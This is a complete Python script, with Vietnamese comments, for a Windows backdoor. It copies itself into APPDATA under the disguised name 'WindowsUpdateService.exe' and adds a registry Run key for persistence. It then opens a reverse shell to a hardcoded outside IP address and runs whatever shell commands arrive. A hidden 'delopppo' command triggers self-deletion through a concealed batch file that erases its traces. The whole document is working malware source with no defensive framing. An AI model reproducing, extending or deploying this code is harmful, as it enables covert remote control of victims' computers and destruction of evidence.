import socket
import subprocess
import time
import os
import sys
import shutil

def add_to_registry():
    try:
        appdata_dir = os.environ['APPDATA']
        target_path = os.path.join(appdata_dir, "WindowsUpdateService.exe")
        
        if not os.path.exists(target_path):
            shutil.copyfile(sys.executable, target_path)
            
            import winreg
            key = winreg.HKEY_CURRENT_USER
            key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
            
            with winreg.OpenKey(key, key_path, 0, winreg.KEY_ALL_ACCESS) as reg_key:
                winreg.SetValueEx(reg_key, "WindowsService", 0, winreg.REG_SZ, target_path)
    except Exception:
        pass

def self_destruct():
    try:
        # 1. Xóa khóa Registry đã tạo
        import winreg
        key = winreg.HKEY_CURRENT_USER
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
        try:
            with winreg.OpenKey(key, key_path, 0, winreg.KEY_ALL_ACCESS) as reg_key:
                winreg.DeleteValue(reg_key, "WindowsService")
        except Exception:
            pass

        # 2. Tạo một lệnh batch ẩn để tự xóa file .exe sau khi tiến trình kết thúc
        bat_path = os.path.join(os.environ['TEMP'], "cleanup.bat")
        current_exe = sys.executable
        
        bat_content = f"""
@echo off
timeout /t 2 /nobreak > nul
del /f /q "{current_exe}"
del "%~f0"
"""
        with open(bat_path, "w") as f:
            f.write(bat_content)
            
        # Chạy file batch ngầm
        subprocess.Popen(bat_path, shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
    except Exception:
        pass
    
    # Thoát chương trình
    sys.exit(0)

def connect_back():
    target_host = '14.244.67.5'
    target_port = 25565
    
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((target_host, target_port))
            
            while True:
                command = s.recv(1024).decode('utf-8')
                if not command:
                    break
                
                # Kiểm tra nếu lệnh là 'delopppo' thì tiến hành tự hủy
                if command.strip().lower() == 'delopppo':
                    s.send(b"[+] Dang xoa sach he thong...\n")
                    s.close()
                    self_destruct()
                    
                if command.lower() == 'exit':
                    break
                
                proc = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                output = proc.stdout.read() + proc.stderr.read()
                
                s.send(output if len(output) > 0 else b"[+] Lenh da duyet nhung khong co phan hoi.\n")
                
            s.close()
            break
        except Exception:
            time.sleep(5)

if __name__ == '__main__':
    add_to_registry()
    connect_back()
